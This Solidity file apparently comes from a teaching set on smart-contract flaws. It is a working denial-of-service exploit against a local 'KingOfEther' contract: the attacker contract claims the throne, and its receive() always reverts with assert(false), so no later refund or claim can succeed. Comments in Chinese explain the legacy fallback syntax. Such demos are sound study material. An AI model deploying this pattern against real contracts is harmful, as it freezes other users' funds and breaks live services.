// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./vulnerable.sol";

contract Attack {
    KingOfEther kingOfEther;

    constructor(KingOfEther _kingOfEther){
        kingOfEther = KingOfEther(_kingOfEther);
    }

    // 你还可以通过使用assert去消耗所有的gas来执行拒绝服务工具
    // 即使调用合约本身没有检查调用是否成功，这个攻击会有效
    /*
        function ()是Solidity 0.6.0以前的fallback函数写法，现代使用receive()和fallback()语法

        function () external payable {
            assert(False) 只能放为真的结果，否则消耗所有gas回滚，所以这个函数必回滚
        }
    */
    receive() external payable {
    //  revert("I refuse service!");
        assert(false);
    }

    function attack() payable public {
        kingOfEther.claimThrone{value: msg.value}();
    }

    function get_address() public view returns (address _addr){
        return address(kingOfEther);
    }
}
